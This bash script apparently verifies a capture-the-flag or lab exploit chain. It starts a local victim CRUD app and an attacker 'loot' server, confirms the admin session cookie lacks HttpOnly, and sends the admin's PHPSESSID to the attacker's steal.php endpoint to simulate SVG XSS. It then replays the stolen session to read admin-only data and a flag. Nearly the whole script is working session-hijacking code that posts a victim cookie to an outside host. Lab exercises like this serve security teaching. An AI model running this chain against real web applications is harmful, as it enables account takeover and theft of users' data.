#!/usr/bin/env bash
# verify_crud.sh -- proves the CRUD takeover chain works (Path 2: SVG XSS).
# The browser-only step (admin's browser running the injected SVG) is simulated
# here with curl so the whole chain can be checked automatically; the live
# version is in the README.
set -euo pipefail
cd "$(dirname "$0")"
BASE=http://127.0.0.1:8082     # victim CRUD app
ATT=http://127.0.0.1:8090      # mallory's own server (attacker)
T=$(mktemp -d)
trap 'rm -rf "$T"' EXIT

echo "=== [1/3] Build & start the victim app (8082) and mallory's server (8090) ==="
docker compose up -d --build crud attacker >/dev/null
for i in $(seq 1 60); do curl -fs -o /dev/null "$BASE/index.php" && curl -fs -o /dev/null "$ATT/" && break; sleep 1; done
echo "    both up."

echo "=== [2/3] Access control + cookie checks ==="
# normal user (attacker) logs in
curl -s -c "$T/mal" -d 'username=mallory&password=mallory123' "$BASE/index.php" -o /dev/null
mal_admin=$(curl -s -b "$T/mal" -o /dev/null -w '%{http_code}' "$BASE/admin.php")
# admin logs in
curl -s -c "$T/adm" -d 'username=admin&password=admin123' "$BASE/index.php" -o /dev/null
adm_admin=$(curl -s -b "$T/adm" -o /dev/null -w '%{http_code}' "$BASE/admin.php")
ADMSID=$(awk '/PHPSESSID/{print $7}' "$T/adm")
if grep -q 'HttpOnly_' "$T/adm"; then HO=yes; else HO=no; fi
echo "    normal user -> admin.php : HTTP $mal_admin   (expect 403)"
echo "    admin       -> admin.php : HTTP $adm_admin   (expect 200)"
echo "    admin session cookie HttpOnly: $HO   (expect no = vulnerable)"

echo "=== [3/3] Takeover: steal admin session to mallory's server, then reuse it ==="
# simulate the admin's browser running mallory's SVG (it posts the cookie to 8090)
curl -s "$ATT/steal.php?c=PHPSESSID=$ADMSID" -o /dev/null
looted=$(curl -s "$ATT/" | grep -o "PHPSESSID=$ADMSID" | head -1)
echo "    mallory's loot server now shows: ${looted:-<nothing>}"
# attacker reuses the stolen session with NO login of their own
taken=$(curl -s -H "Cookie: PHPSESSID=$ADMSID" -o /dev/null -w '%{http_code}' "$BASE/admin.php")
stolen_admindata=$(curl -s -H "Cookie: PHPSESSID=$ADMSID" "$BASE/admin.php" | grep -o 'FLAG-[A-Za-z0-9-]*' | head -1)
echo "    attacker reuses stolen session -> admin.php : HTTP $taken   (expect 200)"
echo "    admin-only data seen by attacker: ${stolen_admindata:-<none>}"
{ echo "CRUD takeover evidence"; echo "normal->admin: $mal_admin"; echo "admin->admin: $adm_admin";
  echo "admin cookie HttpOnly: $HO"; echo "attacker-with-stolen-session->admin: $taken";
  echo "admin data captured: ${stolen_admindata:-none}"; } > evidence/crud_takeover.txt

echo
if [ "$mal_admin" = "403" ] && [ "$adm_admin" = "200" ] && [ "$HO" = "no" ] && [ "$taken" = "200" ]; then
  echo "[PASS] Normal user is blocked; admin cookie is stealable; stolen session grants admin access."
  echo "       Evidence: evidence/crud_takeover.txt"
else
  echo "[FAIL] See output above."; exit 1
fi
